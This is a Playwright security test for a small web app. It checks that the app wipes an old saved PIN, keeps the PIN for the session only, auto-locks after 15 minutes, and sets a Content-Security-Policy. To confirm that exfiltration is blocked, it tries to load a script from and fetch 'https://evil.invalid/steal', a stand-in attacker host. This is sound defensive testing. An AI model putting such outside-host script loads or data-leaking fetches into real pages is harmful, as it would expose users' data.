// 1.0.8 security: PIN kept only while the app is open, auto lock after 15 minutes, Content-Security-Policy on both pages.
// Run: node tests/security.test.js   (serves www/ itself on port 8477). Fake names and PINs only.
const { chromium } = require('playwright');
const http = require('http'), fs = require('fs'), path = require('path');
const { mock } = require('./mock-api');
const ROOT = path.join(__dirname, '..', 'www');
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.png': 'image/png', '.webmanifest': 'application/manifest+json' };
const srv = http.createServer((q, r) => { let f = path.join(ROOT, decodeURIComponent(q.url.split('?')[0])); if (f.endsWith('/')) f += 'index.html'; fs.readFile(f, (e, b) => { if (e) { r.writeHead(404); r.end(); } else { r.writeHead(200, { 'Content-Type': TYPES[path.extname(f)] || 'text/plain' }); r.end(b); } }); });
let pass = 0, fail = 0;
function ok(c, m) { if (c) { pass++; console.log('PASS', m); } else { fail++; console.log('FAIL', m); } }
const iso = d => d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0');
async function pin(p, digits) { for (const k of digits) await p.click(`#sheet [data-k="${k}"]`); await p.click('#sheet [data-k="OK"]'); }
const isLead = p => p.evaluate(() => /, Lead\)/.test(document.querySelector('#bMe').getAttribute('aria-label')));

(async () => {
  await new Promise(r => srv.listen(8477, r));
  const b = await chromium.launch();
  try {
    const M = mock(iso(new Date()));
    const ctx = await b.newContext({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true, serviceWorkers: 'block' });
    const sent = [];
    await ctx.route('https://script.google.com/macros/s/**', async rt => {
      let body; try { body = JSON.parse(rt.request().postData()); } catch (e) { return rt.fulfill({ status: 400, body: 'bad' }); }
      sent.push(body); let res; try { res = { ok: true, data: M.handle(body) }; } catch (e) { res = { ok: false, error: e.message }; }
      rt.fulfill({ status: 200, contentType: 'application/json', headers: { 'Access-Control-Allow-Origin': '*' }, body: JSON.stringify(res) });
    });
    await ctx.route('https://api.github.com/**', rt => rt.abort());
    await ctx.route('https://evil.invalid/**', rt => rt.fulfill({ contentType: 'text/javascript', body: 'window.__evil = 1;' }));
    // an older version left the PIN on the device for good: it must be wiped and not used
    await ctx.addInitScript(() => { if (!sessionStorage.getItem('seeded')) { sessionStorage.setItem('seeded', '1'); localStorage.setItem('pwc_api', 'https://script.google.com/macros/s/TEST/exec'); localStorage.setItem('pwc_me', 'Alex'); localStorage.setItem('pwc_pin', '4321'); } });
    const p = await ctx.newPage(), errs = []; p.on('pageerror', e => errs.push(e.message));
    await p.clock.install();
    await p.goto('http://localhost:8477/index.html'); await p.waitForSelector('#top'); await p.waitForTimeout(500);
    ok((await p.evaluate(() => localStorage.getItem('pwc_pin'))) === null, 'old saved PIN is wiped from the device');
    ok(!(await isLead(p)), 'app opens view only, old saved PIN is not used');
    ok(sent.every(x => !x.pin), 'no PIN is sent before someone types it');

    // sign in as Lead
    const open = async () => { await p.click('#bMe'); await p.waitForSelector('#bLock'); };
    await open(); await p.click('#bLock'); await p.waitForSelector('#sheet [data-k="4"]'); await pin(p, '4321'); await p.waitForTimeout(400);
    ok(await isLead(p), 'Lead PIN turns edits on');
    ok((await p.evaluate(() => localStorage.getItem('pwc_pin'))) === null && (await p.evaluate(() => sessionStorage.getItem('pwc_pin'))) === '4321', 'PIN is kept for this session only, not on the device');

    // still on after 10 minutes with a touch in between, locked after 15 minutes with none
    await p.clock.fastForward(10 * 60 * 1000); await p.click('#view'); await p.waitForTimeout(100);
    ok(await isLead(p), 'still unlocked after 10 minutes');
    await p.clock.fastForward(10 * 60 * 1000); await p.click('#view'); await p.waitForTimeout(100);
    ok(await isLead(p), 'a touch restarts the 15 minutes');
    await p.clock.fastForward(16 * 60 * 1000); await p.waitForTimeout(300);
    ok(!(await isLead(p)), 'locks itself after 15 minutes without a touch');
    ok((await p.evaluate(() => sessionStorage.getItem('pwc_pin'))) === null, 'the PIN is forgotten when it locks');
    const n = sent.length; await p.reload(); await p.waitForSelector('#top'); await p.waitForTimeout(400);
    ok(sent.slice(n).every(x => !x.pin) && !(await isLead(p)), 'after the lock nothing is sent with the PIN');

    // a new app start (new tab = new session) is view only even right after a sign in
    await open(); await p.click('#bLock'); await p.waitForSelector('#sheet [data-k="4"]'); await pin(p, '4321'); await p.waitForTimeout(300);
    const p2 = await ctx.newPage(); await p2.goto('http://localhost:8477/index.html'); await p2.waitForSelector('#top'); await p2.waitForTimeout(400);
    ok(!(await isLead(p2)), 'closing and opening the app asks for the PIN again');
    await p2.close();

    // Content-Security-Policy: outside scripts do not run, on both pages
    for (const page of ['index.html', 'qc.html']) {
      const q = await ctx.newPage(); await q.goto('http://localhost:8477/' + page); await q.waitForTimeout(500);
      const csp = await q.evaluate(() => (document.querySelector('meta[http-equiv="Content-Security-Policy"]') || {}).content || '');
      ok(/script-src 'self'/.test(csp) && /object-src 'none'/.test(csp) && !/script-src[^;]*https?:/.test(csp), page + ': has a Content-Security-Policy with no outside script hosts');
      const ran = await q.evaluate(() => new Promise(res => { const s = document.createElement('script'); s.src = 'https://evil.invalid/x.js'; s.onload = () => res(!!window.__evil); s.onerror = () => res(false); document.head.appendChild(s); setTimeout(() => res(!!window.__evil), 1500); }));
      ok(!ran, page + ': a script from an outside site is blocked');
      const leak = await q.evaluate(() => fetch('https://evil.invalid/steal?x=1').then(() => true, () => false));
      ok(!leak, page + ': the page cannot send data to an outside site');
      await q.close();
    }
    ok(!errs.length, 'no page errors' + (errs.length ? ': ' + errs.join(' | ') : ''));
  } catch (e) { fail++; console.log('FAIL crashed: ' + (e.stack || e)); }
  await b.close(); srv.close();
  console.log(`\n${pass} passed, ${fail} failed`); process.exit(fail ? 1 : 0);
})();
